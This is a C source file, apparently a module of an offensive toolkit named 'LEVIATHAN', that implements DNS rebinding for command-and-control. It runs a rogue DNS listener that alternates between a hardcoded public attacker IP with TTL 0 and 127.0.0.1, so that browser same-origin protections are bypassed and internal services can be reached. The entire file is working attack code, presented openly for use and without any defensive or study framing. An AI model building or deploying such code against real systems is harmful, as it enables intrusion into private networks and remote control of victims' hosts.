/*
 * LEVIATHAN — DNS REBINDING FOR C2
 *
 * Uses DNS rebinding to bypass same-origin restrictions and
 * reach internal services. The attacker's DNS returns the
 * public IP first (short TTL), then returns an internal IP.
 *
 * Math:
 *   DNS TTL manipulation:
 *     query 1: return attacker IP with TTL=0 (forces re-query)
 *     query 2: return 127.0.0.1 or 10.0.0.x (internal IP)
 *   Time window: TTL=0 → browser re-queries immediately
 *   TTL=1 → re-query after 1 second
 *   We use TTL=0 for fastest rebinding
 */

#include "../include/advanced.h"
#include <winsock2.h>
#include <ws2tcpip.h>

#pragma comment(lib, "ws2_32.lib")

void ad_dns_rebinding(void) {
    WSADATA wsa;
    WSAStartup(MAKEWORD(2, 2), &wsa);

    /* Create a UDP socket for DNS listener */
    SOCKET sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sock == INVALID_SOCKET) { WSACleanup(); return; }

    struct sockaddr_in dns_addr = {0};
    dns_addr.sin_family = AF_INET;
    dns_addr.sin_port = htons(53);
    dns_addr.sin_addr.s_addr = htonl(INADDR_ANY);

    if (bind(sock, (struct sockaddr*)&dns_addr, sizeof(dns_addr)) == SOCKET_ERROR) {
        closesocket(sock); WSACleanup(); return;
    }

    /* DNS rebinding state:
     * 0 = first query → return attacker's public IP (TTL=0)
     * 1 = second query → return internal IP (127.0.0.1) */
    static int query_count = 0;

    /* Process DNS queries */
    struct sockaddr_in client;
    int client_len = sizeof(client);
    u8 dns_query[512];

    /* Non-blocking: check once */
    DWORD timeout = 100;  /* 100ms timeout */
    setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, (char*)&timeout, sizeof(timeout));

    int recv_len = recvfrom(sock, (char*)dns_query, sizeof(dns_query), 0,
                           (struct sockaddr*)&client, &client_len);

    if (recv_len > 12) {  /* minimum DNS header is 12 bytes */
        /* Parse DNS header */
        u16 tx_id = (dns_query[0] << 8) | dns_query[1];
        u16 flags  = (dns_query[2] << 8) | dns_query[3];
        u16 qd_count = (dns_query[4] << 8) | dns_query[5];

        /* Extract domain name from query */
        u32 pos = 12;
        while (pos < (u32)recv_len && dns_query[pos] != 0) {
            pos += dns_query[pos] + 1;
        }
        pos++;  /* skip null terminator */
        pos += 4;  /* skip qtype and qclass */

        /* Build DNS response */
        u8 response[512];
        u32 rpos = 0;

        /* Header */
        response[rpos++] = dns_query[0]; response[rpos++] = dns_query[1];  /* TX ID */
        response[rpos++] = 0x81; response[rpos++] = 0x80;  /* flags: std query resp, RA */
        response[rpos++] = 0x00; response[rpos++] = 0x01;  /* QDCOUNT = 1 */
        response[rpos++] = 0x00; response[rpos++] = 0x01;  /* ANCOUNT = 1 */
        response[rpos++] = 0x00; response[rpos++] = 0x00;  /* NSCOUNT = 0 */
        response[rpos++] = 0x00; response[rpos++] = 0x00;  /* ARCOUNT = 0 */

        /* Copy question section */
        memcpy(response + rpos, dns_query + 12, pos - 12);
        rpos += pos - 12;

        /* Answer section */
        response[rpos++] = 0xC0; response[rpos++] = 0x0C;  /* pointer to name */
        response[rpos++] = 0x00; response[rpos++] = 0x01;  /* TYPE A */
        response[rpos++] = 0x00; response[rpos++] = 0x01;  /* CLASS IN */

        /* TTL: 0 on first query (forces rebind), or normal on second */
        u32 ttl = (query_count == 0) ? 0 : 300;
        response[rpos++] = (u8)(ttl >> 24);
        response[rpos++] = (u8)(ttl >> 16);
        response[rpos++] = (u8)(ttl >> 8);
        response[rpos++] = (u8)ttl;

        /* RDLENGTH = 4 (IPv4 address) */
        response[rpos++] = 0x00; response[rpos++] = 0x04;

        /* IP address: alternate between attacker and internal */
        u8 ip[4];
        if (query_count == 0) {
            /* First query: return attacker's public IP */
            ip[0] = 185; ip[1] = 220; ip[2] = 101; ip[3] = 1;
        } else {
            /* Second query: return internal IP (rebind!) */
            ip[0] = 127; ip[1] = 0; ip[2] = 0; ip[3] = 1;
        }
        memcpy(response + rpos, ip, 4);
        rpos += 4;

        /* Send response */
        sendto(sock, (char*)response, rpos, 0,
               (struct sockaddr*)&client, client_len);

        query_count = (query_count + 1) % 2;
    }

    closesocket(sock);
    WSACleanup();
    g_state.mod_count++;
}
